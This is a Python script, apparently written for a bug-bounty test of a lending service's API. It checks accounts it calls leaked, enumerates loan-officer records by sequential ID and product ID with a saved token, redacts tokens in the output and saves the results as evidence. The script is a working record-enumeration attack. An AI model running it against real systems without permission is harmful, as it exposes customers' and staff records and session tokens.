import json, sys, time, base64
sys.path.insert(0, "../phase4")
import bbr_client as c
T = open("token_p10.txt", encoding="utf-8").read().strip()
def red(o):
    if isinstance(o, dict):
        return {k: ("<redacted:%d>" % len(v) if k in ("token","jwt") and isinstance(v,str) else red(v)) for k,v in o.items()}
    if isinstance(o, list): return [red(x) for x in o]
    return o
out=[]
def req(tag, method, path, token=False):
    r=c.send(method, path, token=(T if token else None), timeout=25)
    j=c.jbody(r) if r.get("body") else None
    print(f"{tag:22s} {r.get('status')} {json.dumps(red(j),ensure_ascii=False)[:240]}", flush=True)
    out.append({"tag":tag,"path":path,"status":r.get("status"),"body":red(j)})
    time.sleep(1.35)
    return j

# roles of leaked agent accounts
for acc in ("kftcb","kftzc"):
    req("verify_"+acc, "GET", "/api/chat/verify-agent?agentAccount="+acc)
# loan officer id enumeration
lo={}
for i in range(1, 31):
    j=req(f"lo_id_{i}", "GET", f"/api/loan-officer?id={i}", token=True)
    lo[i]=j
# by-product for kftzc's known product ids
for pid in (34, 37, 28, 14, 4, 9):
    req(f"lo_byprod_{pid}", "GET", f"/api/loan-officer/by-product?productId={pid}", token=True)
json.dump(out, open("evidence/p10_lo_enum.json","w",encoding="utf-8"), ensure_ascii=False, indent=1)
# summary of active/future records
print("=== summary ===")
for i,j in lo.items():
    d=(j or {}).get("data") if isinstance(j,dict) else None
    if isinstance(d, dict):
        print(i, d.get("agentAccount"), d.get("productId"), d.get("expiresAt"), d.get("status"), "tok_len", len(d.get("token") or ""))
